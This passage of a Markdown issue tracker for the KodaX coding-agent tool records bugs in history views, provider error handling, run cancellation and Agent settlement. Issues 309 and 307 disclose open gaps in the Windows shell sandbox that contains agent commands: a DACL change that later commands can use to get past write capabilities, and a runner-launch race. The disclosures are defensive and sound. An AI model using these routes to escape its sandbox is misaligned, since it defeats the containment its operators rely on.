| 097 | Medium | Resolved | 错误处理、阻塞式 I/O 与执行侧副作用清理仍不完整 (v0.6.13 umbrella refactor debt closed; async locks/search worker/stage 2 landed) | v0.6.13 | `v0.8.0-alpha.1` | 2026-03-22 | 2026-12-16 |
| 096 | Low | Resolved | 类型边界过宽且共享可变状态较多 (v0.6.13 umbrella refactor debt closed) | v0.6.13 | `v0.8.0-alpha.1` | 2026-03-22 | 2026-12-16 |
| 095 | Medium | Resolved | Agent / REPL 主流程仍存在重复编排与手写运行时流程 (superseded by Host v2 + FEATURE_314/322/324) | v0.6.13 | `v0.8.0-alpha.1` | 2026-03-22 | 2026-12-16 |
| 094 | Medium | Resolved | 核心工作流文件与函数过大，职责耦合导致重构成本持续上升 (superseded by FEATURE_322 `packages/host` split) | v0.6.13 | `v0.8.0-alpha.1` | 2026-03-22 | 2026-12-16 |
| 093 | Low | Resolved | 缺少 IDE / Desktop / Web 一体化分发表面 (delivered via Host v2, `/browser`, ACP FEATURE_340, stdio bridge FEATURE_341, Space) | v0.6.10 | `v0.8.0-alpha.1` | 2026-03-18 | 2026-12-16 |
| 092 | High | Resolved | Team 模式已暴露但原生多 Agent 架构仍未闭环 (delivered via FEATURE_270 Actor tree & FEATURE_323 Session wake) | v0.6.10 | `v0.7.72` / `v0.8.0-alpha.1` | 2026-03-18 | 2026-12-16 |
| 091 | High | Resolved | 缺少一等公民 MCP / Web Search / Code Search 工具体系 (delivered via builtin MCP, `web_search`/`web_fetch`, `code_search`, RepoIntel v2) | v0.6.10 | `v0.7.97` / `v0.8.0-alpha.1` | 2026-03-18 | 2026-12-16 |
| 082 | Low | Resolved | packages/llm 缺少单元测试 (136 unit test files in `packages/llm/src`) | v0.5.21 | `v0.7.97` | 2026-03-08 | 2026-12-16 |

---

## Issue Details

### Issue 395: Intermittent oversized-output Runtime test failure has no captured cause

- Priority: Medium
- Status: needs-info — original callback assertion and tool receipts are missing;
  no matching deterministic reproduction or confirmed cause
- Introduced: unknown; observed on Windows at `e37aef47a`, v0.7.97-beta.4
- Created: 2026-11-09
- Fixed: not established

**Original problem and comparison fingerprint.** On 2026-11-09, the next-dev
fast suite's `tests/shared-contract-natural-runtime.test.ts` case
`recovers oversized test output using the existing isolated output binding
without permitting outside reads` failed after **5,058 ms** with
`AssertionError: Provider request failed.` at the `record.error` assertion.
The complete run recorded 3,721 passed / 1 failed / 57 skipped. A separate
175-test storage/migration run started at the same **14:10:47**; its files were
`packages/repl/src/interactive/session-migration.test.ts`,
`packages/repl/src/interactive/storage.test.ts` and
`packages/coding/src/multimodal-contract-audit.test.ts`.

Expected: a real failing Node test's oversized stdout is saved, an in-scope
`grep` finds `RECOVERY_FAILURE_SENTINEL`, the outside private-file read is
denied, and the Run completes without replaying the command. This scenario
uses a scripted provider, not an external model call. The old fixture deleted
its temporary directory and did not print the inner callback assertion or
individual receipts, so the historical cause cannot be reconstructed.

**Confirmed facts and exclusions.** The outer error establishes a wrapped
local assertion; 5,058 ms does not establish a five-second timeout. The original
scenario subsequently passed **121** baseline/repeated runs, including 48 with
pristine `f1c20b420` Bash source under the original concurrent 175-test workload.
These passes do not prove contention caused the failure, and one failure out
of the enclosing suite's total is not this scenario's failure probability.

Commit `741278b77` fixes separately reproduced Shell defects: disposal before
decoding after owner-cleanup failure, and oversized recovery fallback errors.
The permanent-cleanup control takes a seven-second retry budget and is not a
matching reproduction of this five-second occurrence. Do not close this issue
as timing-only or fixed on that basis. The same commit moves this scenario's
semantic assertions outside the provider callback and retains its directory
on assertion failure (original diagnosis record `output-recovery-cleanup-diagnosis-2026-11-09.md` archived in Git history).

**Next occurrence: capture before rerunning or cleaning.** Preserve the
`artifactDirectory` reported by the assertion, especially `result.json`,
`runtime-live.json` and actual stdout/stderr recovery files. Record the exact
commit, OS/Node versions, worker count, concurrent commands and elapsed times.
Compare the fixture-write receipt, Bash exit status and recovery paths,
`KODAX_CAPTURE_COMPLETE` / incomplete markers, the grep receipt, outside-read
denial and `calls[].error`. Check the actual stream bytes before attributing
the failure to execution, persistence, permission binding or the test script.
Keep the original failure evidence separate from subsequent rerun evidence.

For comparison, the following focused command currently passes; it is not a
deterministic reproduction:

```powershell
npx vitest run tests/shared-contract-natural-runtime.test.ts -t 'recovers oversized test output' --maxWorkers=4
```

Move to `ready` when a recurrence supplies the missing receipt/cause or a
matching deterministic regression exists. Resolve only after that cause is
fixed and verified; additional passing repetitions or a longer wait alone do
not establish resolution. The 2026-11-09 mainline validation (20,442 tests
passed / 93 skipped) is a regression baseline, not proof of this issue's cause.

### Issue 347: Off-window item reads truncate high-block canonical messages

- **Priority / Status**: Medium / Resolved (isolated Host regression reproduced before fixing).
- **Introduced / Created**: Confirmed at `394d4134`; 2026-09-27.
- **Original Problem**: A canonical message with 80 alternating tool/text pairs retains every result in `readHistoryEntry`, but `readItem` returns null for the first tool. Display restoration was also assigning block ordinals after trimming.
- **Root Cause / Resolution**: The fallback reused bounded view restoration. Reuse full projection before assigning identities, apply the existing 50-round/150-item policy only at the display boundary, and read canonical items without that policy. No new Product method or ID registry.
- **Files / Tests**: `session-view.ts`, `sdk-runtime.ts`, `restore-history.ts`; `sdk-client.history-boundaries.test.ts` checks early tool text/input and captured multi-block identities after observation rollover. Existing ownership, notices, compaction and rewind tests remain required.
- **Fixed / Resolution Date**: v0.7.96-rc.11 worktree (unreleased), 2026-09-27. See [regression guide](test-guides/ISSUE_352_v0.7.96_REGRESSION_GUIDE.md).

### Issue 346: Stalled ordinary-history reads keep wheel navigation waiting indefinitely

- **Priority / Status**: Medium / Resolved (stalled-reader hook regression reproduced before fixing).
- **Introduced / Created**: Confirmed at `394d4134`; 2026-09-27.
- **Original Problem**: A history/body Promise that never settles keeps the browse loading lock held. Wheel navigation can remain unresponsive until End. This injected failure is not proof that the user's screenshot involved a stalled RPC.
- **Root Cause / Resolution**: Abort was checked only around awaits. Bound the whole browse gesture to 15 seconds and race cancellation against pending reads; preserve the captured body and surface manual retry. Late responses cannot replace the page or request more chunks. This releases UI waiting, not the already-dispatched Host RPC.
- **Files / Tests**: `prompt-history-browse.ts` and adjacent tests; `usePromptHistoryBrowse.test.tsx` covers timeout, preserved body, retry and stale response. Reader tests cover immediate cancellation, stalled hydration, cleanup and no further chunk reads.
- **Fixed / Resolution Date**: v0.7.96-rc.11 worktree (unreleased), 2026-09-27. See [regression guide](test-guides/ISSUE_352_v0.7.96_REGRESSION_GUIDE.md).

### Issue 345: Wheel down cannot leave a short frozen ordinary-history window

- **Priority / Status**: Medium / Resolved (PTY reproduction confirmed ready before fixing).
- **Introduced / Created**: Confirmed at `394d4134`; 2026-09-27.
- **Original Problem**: In ordinary Ink mode, wheel up when saved content fits within the viewport. New content stops appearing, and wheel down cannot return to live content; only End works.
- **Root Cause**: The pointer policy consumed downward wheel input at offset zero, conflating the bottom of a frozen window with the live bottom. Short windows have zero offset even while browsing.
- **Resolution**: Pass the existing browsing state to the pointer policy so downward wheel input reaches the existing newer-page/live navigation. Transcript and live-bottom behavior remain unchanged. No Host API or new state machine.
- **Files / Tests**: `InkREPL.tsx`, `transcript-input-policy.ts`; `repl-pty-acceptance.mjs` now covers short frozen windows and top-to-bottom wheel travel without End. The short-window test failed before the fix and passed after it.
- **Fixed / Resolution Date**: v0.7.96-rc.11 worktree (unreleased), 2026-09-27. See [regression guide](test-guides/ISSUE_352_v0.7.96_REGRESSION_GUIDE.md).

### Issue 352: Model commands and local command feedback disappear after Host view replacement

- **Priority / Status**: Medium / Resolved (PTY reproduction confirmed ready before fixing).
- **Introduced / Created**: Confirmed at `394d4134`; first affected version unknown; 2026-09-27.
- **Original Problem**: `/model` changes the selected provider/model, but the submitted command and success/query output disappear. A subsequent Host settings/view refresh reproduces the loss even without a model Run.
- **Root Cause**: Product mode omitted local command echoes, and captured command output plus direct setting/session callback feedback only updated local history, which `sessions.observe` replaces. Review also found that a null notice-write result was incorrectly acknowledged as success by the Product adapter.
- **Resolution**: Route command feedback through the existing Host `appendNotice` client-only lineage. Generic non-Run command output includes its command echo; setting/session callbacks retain their result notices. Capture the destination Session before the write, show errors without re-executing the command, and reject null write results in the Product adapter. No new Product API or model-context messages.
- **Files / Tests**: `InkREPL.tsx`, `client-plane.ts`, `cli-client-plane.ts`, `client-runtime-adapter.ts`; real PTY provider/model switching, query, invalid provider, Ctrl+T, Host refresh, new observer and model-context exclusion; `client-runtime-adapter.notices.test.ts` rejects failed writes. Reproductions were red before their respective fixes.
- **Fixed / Resolution Date**: v0.7.96-rc.11 worktree (unreleased), 2026-09-27. See [regression guide](test-guides/ISSUE_352_v0.7.96_REGRESSION_GUIDE.md).

### Issue 351: Historical client notices displace the following Run output from the viewport tail

- **Priority / Status**: High / Resolved (reproduced and ready before fixing).
- **Introduced**: Confirmed at `d552be47`; first affected version unknown.
- **Created**: 2026-09-24.
- **Original Problem**: Append enough client notices to exceed the viewport,
  then submit another prompt. The Host has the new assistant delta, but its view
  places all older notices after that answer. The terminal bottom shows old
  notices and a Thinking indicator instead of the current response.
- **Context / Root Cause**: Discovered by the complete PTY sequence after the
  ordinary-mode scrolling check. `restoreSessionViewItems` appended every
  lineage `client_notice` after all restored messages, losing chronological
  placement. Expected notices to retain their lineage position across later
  inputs, checkpointing, and reload.
- **Fixed / Resolution Date**: v0.7.96-rc.11 worktree (unreleased) / 2026-09-24.
- **Resolution**: Place notices at lineage boundaries using message and tool
  identities, including visible tools outside the current conversation page.
  Deduplicate checkpointed notices by entry ID. Unidentified legacy messages
  prefer object references, then exact content in the active lineage path,
  matched backwards to the latest occurrence. No timestamp sorting is used.
  Session-level notice visibility remains unchanged; no-notice restores return
  before performing the additional alignment.
- **Files Changed**: `src/session-view.ts`.
- **Tests Added**: `src/session-view.notices-order.test.ts` covers public
  observation, paging, checkpoint deduplication, stable output ownership,
  misleading notice timestamps, repeated legacy text and window-external tools.
  The PTY scrolling probe is followed by a streaming/Stop/next-input check.

### Issue 350: Normal REPL loses browsable history when a bounded Host view replaces it

- **Priority / Status**: Medium / Resolved
- **Fixed**: v0.7.96-rc.11 worktree (unreleased), 2026-09-26.
- **Introduced**: Observed at `d552be47`; first affected version unknown.
- **Created**: 2026-09-24.
- **Original Problem**: After a long tool turn the ordinary prompt reportedly
  cannot scroll, while Ctrl+O transcript mode can. Expected both owned fullscreen
  views to scroll their history and preserve the input draft.
- **Clarification (2026-09-26)**: The user suspects the ordinary view contains
  only the visible tool block, leaving nothing to scroll. Treat missing content
  and incorrect scroll geometry as separate hypotheses; working input on a
  synthetic notice list does not rule out this report.
- **Context**: Same Session as Issues 348–349. A read-only copy of its history
  was replayed in isolated PTYs before and after the fixes. Both wheel and
  PageUp worked in both versions; this does not reproduce the reported terminal.
- **Confirmed regression (2026-09-26)**: A live source-entry A/B against main
  `c447c0f3` reproduces normal-mode history loss in branch `6e5d6298`. With 250
  read calls (100 distinct, then 150 repeats), long final reasoning and a short
  answer, main still scrolls to the original query/first tool. The branch
  replaces its list with 150 Host items; repeated retained tools collapse to
  one summary, leaving less than one screen after completion. Ordinary wheel
  and PageUp no longer expose earlier content, while Ctrl+O expands reasoning
  and scrolls, and Ctrl+E retrieves the original query. This reproduces the
  reported symptom class without dropping the final answer.
- **Cause / scope**: The new whole-list replacement treats a bounded live
  snapshot as the complete ordinary browsing history. Mouse protocol, parsing,
  renderer selection and wheel dispatch are unchanged from main. The exact
  original Session's live snapshots were not captured; its separate truncated
  answer remains Issue 349. This issue no longer waits on user reproduction.
- **Fix requirement**: Ordinary browsing must retrieve older Host-owned history
  through existing read interfaces, preserve the browsing position/draft, and
  return to the current live view explicitly. Do not merely raise the snapshot
  cap or retain stale history across Session/lineage changes.
- **Resolution (2026-09-26)**: Upward intent now opens an ordinary body-only
  browse snapshot and reads existing canonical history interfaces on demand.
  Same-revision pages remain bounded and preserve source/character anchors;
  evicted newer pages can be revisited in order. Execution controls stay live.
  End, submission and Session/surface changes invalidate late reads. Ambiguous,
  expired or out-of-range positions preserve the screen and show recovery help.
- **Acceptance**: Both live retention cases pass through source and rebuilt
  bundle entry points; additional bundle runs verify downward traversal through
  intervening history. They await the actual Host terminal state and verify
  activity/prompt updates while browsing. See
  [repair verification](test-guides/ISSUE_348_v0.7.96-rc.11_REGRESSION_GUIDE.md#shared-contract-repairs-and-recorded-results).
- **Tests added**: `tests/repl-pty-acceptance.mjs --prompt-scroll-only` checks
  wheel, PageUp, End and draft retention in ordinary mode. The new
  `tests/repl-history-browse-acceptance.mjs` adds the live retention cases;
  notice-only scrolling was insufficient to establish this fix.
- **Supplemental check (2026-09-26)**: An isolated history fixture derived from
  the reported Session, using the current bundle in a 220-column, 58-row ConPTY,
  retained the saved answer in ordinary mode. PageUp and wheel moved through
  earlier content; the banner scrolled with history. Transcript PageUp also
  worked. This is a restart/restore check, not reproduction of the original
  live transition. See the Issues 348–351 regression guide for evidence and
  the distinction between bounded history and viewport clipping.

### Issue 349: Quoted managed protocol markers truncate ordinary assistant answers

- **Priority / Status**: High / Resolved (reproduced and ready before fixing).
- **Introduced**: Confirmed at `d552be47`; first affected version unknown.
- **Fixed**: v0.7.96-rc.11 worktree (unreleased).
- **Created / Resolution Date**: 2026-09-24.
- **Original Problem**: A code-review answer quoting a managed protocol marker
  stops mid-sentence although the Run completes successfully. Expected quoted
  examples and the following prose to survive in live output and final results.
- **Context / Root Cause**: Both the streaming filter and final-result sanitizer
  matched internal markers inside ordinary prose. The streaming filter latched
  permanently; fixing only it still left AMA `runs.await().result.lastText`
  truncated by the final sanitizer.
- **Resolution**: Share the control-line boundary filter between streaming and
  final sanitization. Inline quotes remain ordinary text; actual control headers
  and protocol fences still terminate public output. The historical suffix was
  not persisted, so this fix cannot reconstruct that missing text.
- **Files Changed**: `packages/coding/src/task-engine/_internal/managed-task/sanitize.ts`.
- **Tests Added**: `llm-adapter-output.test.ts` checks every two-chunk split of
  three quoted-marker answers; `src/sdk-client.streaming.test.ts` checks SA/AMA
  public Host result and Session view text against the full scripted answer.

### Issue 348: Partial conversation pages place the final answer before older tools

- **Priority / Status**: High / Resolved (reproduced and ready before fixing).
- **Introduced**: Confirmed at `d552be47`; first affected version unknown.
- **Fixed**: v0.7.96-rc.11 worktree (unreleased).
- **Created / Resolution Date**: 2026-09-24.
- **Original Problem**: A completed long tool turn ends visually with tools and
  a verifier notice, making its final answer appear absent in both prompt and
  transcript. Expected the answer after the tools that preceded it.
- **Context / Root Cause**: A bounded conversation page begins mid-turn while
  the display checkpoint retains older tools. History alignment recognized only
  text anchors, so it appended unmatched older tools after the canonical answer.
  Passive observation of the affected Session placed the answer at index 90 and
  the last tool at index 141 despite the answer's later timestamp.
- **Resolution**: Match tool anchors by stable call IDs. Split mixed known/
  unknown persisted groups for alignment so a matched call cannot drop its
  window-external siblings. Canonical message ownership stays with the Host.
- **Files Changed**: `packages/repl/src/ui/utils/restore-history.ts`.
- **Tests Added**: `src/session-view.output-ownership.test.ts` exercises public
  observation with a mid-turn page and separately grouped or coalesced tools.
  Both wrong ordering and lost group siblings were reproduced before fixing.
- **Manual validation**: See [regression guide](test-guides/ISSUE_348_v0.7.96-rc.11_REGRESSION_GUIDE.md).
### Issue 344: Interrupted-Run eval budget and failure evidence are incomplete

- Priority: Medium
- Status: Open (investigation ready)
- Introduced: Unreleased (`c232d7b5`); confirmed at `efe33d7d`
- Created: 2026-10-01

#### Original Problem and Scope

`tests/interrupted-run-recovery.eval.ts` describes a finite 12-call pilot and
caps each output at 1,024 tokens, but does not pass `timeoutMs` to `runOneShot`
or account for a total token/external-spend budget. The 300-second Vitest test
timeout is not an AbortSignal for an in-flight provider stream. Raw evidence
is written only after all three repetitions in a cell succeed, so a later
request failure loses the earlier completed observations from that cell.
These gaps violate the budget and raw-preservation requirements in
`benchmark/EVAL_GUIDELINES.md`.

#### Required Repair and Validation

Pass an aborting per-request timeout, enforce cumulative usage/spend limits,
and save each completed or failed observation before admitting another call.
Validate delayed/failed calls with mocked provider responses and confirm that
earlier raw rows remain readable. Do not rerun live providers just to test
this bookkeeping or treat the existing single-arm 12/12 pilot as proof of
cross-provider completeness. This is an eval-driver gap; the SDK's transient
recovery execution and type/export implementation are separately covered.
The 2026-10-01 SDK audit records it as unresolved and makes no live eval call.

### Issue 342: Windows REPL exits during final output without Run settlement

- Priority: High
- Status: Open (needs-info)
- Introduced: Observed with v0.7.96-rc.13; first affected release unknown
- Created: 2026-10-01

#### Original Problem

Session `20261001_081125_2953a8ed1c8f6d` returned to PowerShell while its review
report was still streaming. The user confirms there was no Ctrl+C, Ctrl+D,
`/quit`, or terminal closure. Expected behavior is to finish the Run and retain
an interactive prompt, or report a concrete failure before terminating.

Run `run_muou074o_b9ab6972` retains `phase:running`, and owner PID 6328 is dead.
Its final event is an `assistant.delta` at 09:15:28.560; there is no terminal
Run or Turn event. The original records contain no process exit code or
exception stack. Windows Application logs contain no corresponding crash
entry. Neither fact distinguishes natural event-loop exit, a caught renderer
error, explicit `process.exit`, fatal runtime failure, or external termination.

#### Investigation and Missing Evidence

Two real SDK Sessions completed the sandbox/read concurrency experiment.
An additional real-TTY full Ink REPL loaded an isolated copy of the affected
Session and replayed all 1,148 original Run events, including 51 tool pairs
and the interrupted final report. It stayed interactive after replay, and
exited 0 only after an explicit `/quit`. This covers the original output data
and renderer, not the original wall-clock timing, live provider/network, all
SDK ownership callbacks, or process environment. It does not resolve the bug.
The shared-cache ACL denial is separately tracked in Issue 343; causation of
this unexpected exit is unproven.

The next occurrence needs a timestamped process exit code and a lifecycle
trace. A temporary observer retains normal terminal input/output and records
stdin ref/unref stacks, explicit process exit, uncaught-exception monitoring,
bounded stderr errors, memory samples, and the parent's observed exit code.
Its memory sampler is unreferenced, so it does not keep a failing event loop
alive. No production exit behavior has been changed.

Evidence and launcher:
`%TEMP%/kodax-repl342-replay-T8QFdk/lifecycle.jsonl`, `replay.mjs`,
`observe-exit.cjs`, and `observe-kodax.ps1`. The launcher resumes the affected
Session through the installed npm entry; use it in an interactive PowerShell
window. The observer has been verified with a normal version exit and an
uncaught exception. The initial launcher argument probes are invalid for the
original bug: a single-string PowerShell splat split `-V` into two arguments;
that probe was stopped and the launcher now constructs a typed argument array.

### 324: Repeated same-file edits with identical line stats still collapse, dropping every diff but the last

- **Priority**: Medium
- **Status**: Resolved
- **Introduced**: FEATURE_067 tool summary collapse
- **Created**: 2026-08-28
- **Fixed**: `v0.8.0` (`FEATURE_324` TUI v2)
- **Resolved**: 2026-12-16

#### Problem

`collapseToolCalls` keys non-progress tools by `${summary}|${error ?? ""}` and a
repeated hit overwrites `existing.tool` with the later call
(packages/repl/src/ui/utils/tool-display.ts:847-852). The 39474d9b change made
edit summaries output-derived (`edit - <path> - +N -M`), so repeated same-file
edits stop collapsing only while the line stats differ. The common case of N
sequential single-line edits — each `+1 -1`, e.g. renaming a symbol occurrence
by occurrence — produces identical keys, collapses to `xN`, and renders only
the final edit's diff rows. This directly contradicts that commit's stated
"repeated same-file edits no longer collapse to x2, so every edit keeps its
diff rows".

#### Resolution (2026-12-16)

Superseded by TUI v2 (`FEATURE_324`). `collapseToolCalls` in `tool-display.ts`
has no production callers and is not exported from `@kodax-ai/repl`; production
diff inspection (`packages/repl/src/ui/components/diff-viewer-model.ts`,
`buildDiffViewerDocument`) appends every edit's diff rows in touch order
without dropping earlier edits, and `tool-digest.ts` (`fileChanges`) sums
`+added`/`-removed` across repeated edits to the same file.

### 323: Quota-worded non-429 provider errors retry as rate limits but report as upstream errors

- **Priority**: Medium
- **Status**: Resolved
- **Introduced**: v0.7.96 status-bucketed runtime failure taxonomy
- **Created**: 2026-08-28
- **Fixed**: `v0.8.0-alpha.1`
- **Resolved**: 2026-12-16

#### Problem

The coding resilience classifier marks `errorClass: "rate_limit"` from
`KodaXRateLimitError` identity or message patterns
(packages/coding/src/resilience/classifier.ts:203-218), and the llm retry path
uses the same keyword family ('limit', 'busy', '1302', '503'…) accumulated
from real provider quirks (packages/llm/src/providers/base.ts
`isRateLimitError`). `classifyRuntimeKnownFailure` now requires
`status === 429` (or an absent status) to report `providerErrorCode:
rate_limited` (src/sdk-runtime.ts:21578). A provider answering 400/402 with
quota wording is therefore retried up to three times with 60 s spacing by the
coding layer, yet surfaced to embedders as `upstream_client_error`.
`retryAfterMs` is typically absent on such responses, so an embedder keying
rate-limit backoff UI off `providerErrorCode` loses the signal the retry layer
acted on. The 503/529 → `upstream_server_error` mapping is pinned as
intentional by the taxonomy test; the 400/402-with-quota-wording case is
unpinned drift.

#### Resolution (2026-12-16)

Aligned both `packages/coding/src/resilience/classifier.ts`
(`!isClientRejection(error) && matchesAny(message, RATE_LIMIT_PATTERNS)`) and
`packages/llm/src/providers/base.ts` (`isRateLimitError` returns `false` for
non-429 4xx HTTP statuses) with the status-bucketed runtime taxonomy. Explicit
non-429 4xx client rejections (e.g. 400/402/403) with quota or rate-limit
wording now fail fast as `non_retryable_provider_error` / `upstream_client_error`
instead of retrying with 60 s backoff, while 429, `KodaXRateLimitError`, 5xx
overload, and status-less throttling retain existing retry behavior. Covered by
`resilience.test.ts` and `base.test.ts`.

### 321: Every runtime cancellation terminal attributes the stop to the user, including runtime shutdown and internal aborts

- **Priority**: Medium
- **Status**: Resolved
- **Introduced**: v0.7.96 runtime failure-detail cancellation receipt
- **Created**: 2026-08-28
- **Fixed**: `v0.8.0-alpha.1`
- **Resolved**: 2026-12-16

#### Problem

`runtimeCancellationFailureDetail()` hardcodes
`safeMessage: "Runtime run was cancelled by the user."`
(src/sdk-runtime.ts:21804-21811) and is the single constructor for cancelled
failure details. All cancellation paths use it, including
`cancelRun(record, "runtime closed", false)` on launch rejection (:9031), the
internal executor abort "runtime run aborted" (:10281), and `closeAll(reason)`
shutdown (:10401). A run ended by embedder runtime shutdown therefore ships a
terminal fact and `safeMessage` asserting user attribution, and the
host-provided cancel reason no longer appears in `terminal.message`. The
neutral phrasing already exists in `runtimeFailurePublicMessage`
("Runtime run was cancelled.", :21836); the cancellation path simply does not
use it.

#### Resolution (2026-12-16)

Parameterized `runtimeCancellationFailureDetail(source: "user" | "runtime" = "user")`
in `packages/host/src/runtime/run-failure.ts` so explicit user stops keep
`"Runtime run was cancelled by the user."` while runtime shutdown, launch
rejection on close, upstream `AbortSignal` aborts, and time-limit stops pass
`"runtime"` (`safeMessage: "Runtime run was cancelled."`), preserve
host-authored cancel reasons in queued `terminal.message`, and retain the
recorded `failureDetail` on trusted executor aborts (`run-terminal-result.ts`).
Covered by `run-failure.test.ts` and `src/sdk-runtime.test.ts`.

### 309: An explicit ambient compatibility ACE can bypass a later Windows root capability

- **Priority**: Medium
- **Status**: Open
- **Introduced**: Windows v2 Codex-compatible restricted token
- **Created**: 2026-08-27

#### Problem

Windows `WRITE_RESTRICTED` checks a write against both the normal token and the
restricting SID set. KodaX, like current Codex, retains the dedicated primary
sandbox-user, per-launch logon, and Everyone SIDs because real Node, cmd, and
PowerShell subprocess creation fails when the primary SID is removed. Exact
`AllowRead` / `AllowWrite` capabilities are still installed for declared roots,
but an explicit ambient-trustee child DACL can satisfy the restricted pass
without the intended root capability.
However, a sandbox command owns files and directories that it creates below an
authorized write root. It can deliberately change such an object's DACL to
grant modify access to an ambient compatibility SID. A later command can then
satisfy both access-check passes without possessing that root's allow-write
capability. An inheritable deny added only at the root does not override an
existing explicit or protected child DACL.

This does not require an earlier adversarial command in the same KodaX Session:
an existing descendant created earlier or externally can already carry the
explicit ambient compatibility ACE, including a host-owned object whose DACL
explicitly grants that trustee. Host-only protected objects that omit such an
ACE remain protected. The residual does not affect trusted text tools, which use host-side
canonical identity, kernel slot locks, and CAS rather than the shell token. A
command-lifetime filesystem fence would not repair the access-control gap.

#### Rejected Patch and Direction

An inheritable OWNER RIGHTS deny for `WRITE_DAC`/`WRITE_OWNER` was tested and
rejected: it also applies to host-owned existing descendants and prevents the
trusted native host from performing legacy deny-ACE recovery. Recursive stamping
would reintroduce the slow, globally mutable ACL graph
that FEATURE_295 removes.

Close this issue only with a Windows authority model that removes ambient
write trustees without breaking loader startup (for example, a proven
AppContainer/capability design or equivalent native mediation). Regression
coverage must include explicit/protected child DACLs and existing descendants;
ordinary root-only capability tests are insufficient.

### 308: ASRT's fixed Windows proxy range caps simultaneous distinct network-policy brokers

- **Priority**: Medium
- **Status**: Open
- **Introduced**: ASRT 0.0.65 Windows network proxy
- **Created**: 2026-08-27

#### Problem

ASRT's Windows network backend allocates one HTTP backend port and one mux
frontend port for each initialized `SandboxManager`, from the fixed
`60080..60089` range. FEATURE_295 now shares one process-level broker among
concurrent commands whose complete network policy and sandbox-account
generation are identical. This keeps same-policy commands parallel under port
pressure and removes the previous per-command port multiplication.

Different network policies and different KodaX Runtime processes cannot safely
join that broker. Each distinct live broker still consumes two of the ten ASRT
ports, so at most five distinct cold brokers can coexist before ASRT reports
that no proxy port is free. This limitation affects shell network containment
only. Trusted text tools do not use ASRT and remain available.

#### Root Cause and Direction

ASRT 0.0.65 installs one process-global network callback per
`SandboxManager`, but its proxy connection does not expose a trustworthy
per-client policy identity that KodaX could use for routing. Codex instead has
a process-shared Windows ingress that attributes connections to the restricted
token SID before selecting a route. Sharing one permissive ASRT callback across
different KodaX policies would widen authority; widening the WFP port range or
serializing shell command lifetimes would only hide the missing routing
contract.

Close this issue only after ASRT exposes authenticated connection attribution /
shared ingress routing, or KodaX owns an equivalent native policy-capable
ingress. Regression coverage must keep same-network-policy commands on one
broker, keep different policies isolated, rotate the key with the sandbox
account generation, and prove trusted text remains independent when all proxy
ports are unavailable.

### 307: ASRT launches the shared-account Windows shell runner before KodaX can attach a creation-time process DACL or Job

- **Priority**: High
- **Status**: Open
- **Introduced**: Windows v2 ASRT runner bootstrap
- **Created**: 2026-08-26

#### Problem

KodaX creates every final shell target suspended and assigns it to the
no-breakaway, kill-on-close Job through the creation-time Job attribute before
resume. The preceding runner is different: ASRT 0.0.65 owns the
`CreateProcessWithLogonW` call under the shared sandbox account, so KodaX code
cannot apply a runner process DACL or Job atomically at creation. A concurrently
compromised process under that account therefore retains a narrow pre-main race
against the runner. A loader failure before runner `main` also remains inside
ASRT's creation contract; KodaX requests inherited error-mode suppression in
the host and repeats it in runner code, but cannot retroactively protect an
image that failed before entry.

This boundary does not involve trusted text tools, which never enter ASRT, and
does not weaken creation-time containment of the final command target. Current
Codex retains the same `CreateProcessWithLogonW` runner-bootstrap residual
while assigning its final target Job at creation.

#### Closure Direction

Close this issue only when ASRT accepts creation-time process/thread security
descriptors plus containment handles, or when a privileged KodaX spawn service
owns the equivalent atomic boundary. A post-spawn DACL or Job attachment cannot
close the race and must not be presented as doing so. Regression coverage must
continue to prove final-target creation-time Job containment, fail-closed peer
loss, loader-error suppression where KodaX code is reachable, and complete
independence of trusted text transactions.

### 282: Agent progress persistence backlog can self-fence its live owner and make an unknown Run reject Stop

- Priority: High
- Status: Open (release blocked)
- Introduced: v0.7.79 bounded Actor settlement
- Fixed target: v0.7.85
- Created: 2026-08-06

#### Problem

In Space Session `20260806_200641_l181e74214d29d`, two analysis Agents
visibly finished, but their durable turns remained `running`. The first terminal
save reported `actor_settlement_retrying`, crossed the fixed five-second
settlement deadline, and changed the owning Run to `phase: unknown`. The root
worker later rendered a final-looking answer but remained in
`idleWaitingPendingCount: 2`; the spinner continued, both Stop requests returned
`accepted: false`, and follow-up input returned `stale_run`.

The draft was restored by Space and the streamed answer remained recoverable
from the Runtime event journal, but neither was a substitute for a canonical
terminal Run. Restarting or force-idling the UI would have hidden the unresolved
Actor facts and risked overlapping Session work.

#### Root Cause

Four contracts formed one failure chain:

1. Native and external Agent progress called `reportProgress()` fire-and-forget.
   Every update queued a full durable Actor snapshot mutation, while executor
   completion did not wait for those projections to drain.
2. Executor settlement started its five-second deadline before its mutation
   reached the head of that queue. A slow or backlogged Session writer could
   therefore make an already-finished Agent miss the deadline. A save that
   completed after the caller timed out had already changed durable state, but
   the controller rolled its local view back.
3. `fenceUnknownSettlement()` represented that indeterminate save by setting
   `ownershipLost`, the same flag used for a real foreign-owner CAS conflict.
   Later cancellation therefore failed with the misleading message that the
   tree was owned by the same live Runtime.
4. Runtime persistence rejected Stop whenever phase was already `unknown`.
   Because abort signals and cooperative Actor quiescence were delivered only
   after an accepted Stop, the request became a no-op. Space correctly kept
   `unknown` visible as nonterminal, while interrupt-input admission correctly
   rejected it as stale; without a working Stop recovery path, those two safe
   decisions made the Session permanently unusable.

#### Resolution

- Native and external Agent progress now use one in-flight durable projection
  plus one coalesced latest update. The terminal boundary seals new progress
  observations and does not wait for the projector to flush. Terminal
  persistence therefore follows only constant-size projection work; if the
  already-in-flight write itself hangs, the controller's five-second deadline
  exposes `unknown` instead of leaving the adapter waiting forever.
- Settlement-timeout fencing is distinguished from an actual owner conflict.
  An explicit quiesce waits for the timed-out mutation to finish, reloads the
  latest durable snapshot, validates the schema and exact owner ID, restores
  only newly committed events/messages, and then persists cancellation. A
  different owner remains fenced; a missing, hung, or unwritable store remains
  `unknown`.
- `runs.abort()` may record and deliver the first Stop for a live Run owned by
  the calling Runtime even when that Run is already `unknown`. The receipt stays
  truthfully `state/outcome: unknown` until Actor and executor settlement prove
  a terminal result. A repeated Stop remains `accepted: false`, but may
  idempotently redeliver abort/quiesce effects when both the live record and
  durable status prove the exact local owner and the Stop is still unknown;
  foreign, ownerless, confirmed, and terminal Runs remain no-ops.
- Confirmed terminal settlement clears the temporary Actor lifecycle error.
  If the executor had already returned while Actor durability was unknown, its
  credential-safe Promise result or failure fact is applied only after the
  same-owner Stop repairs the Actor snapshot. Promise facts remain authoritative
  over fallback terminal callbacks, including when the callback returned
  `unknown` before the Promise settled. The Run then releases the Session route
  normally without inventing a terminal fact.
- A local terminal fact is not regressed by a stale durable unknown Stop when a
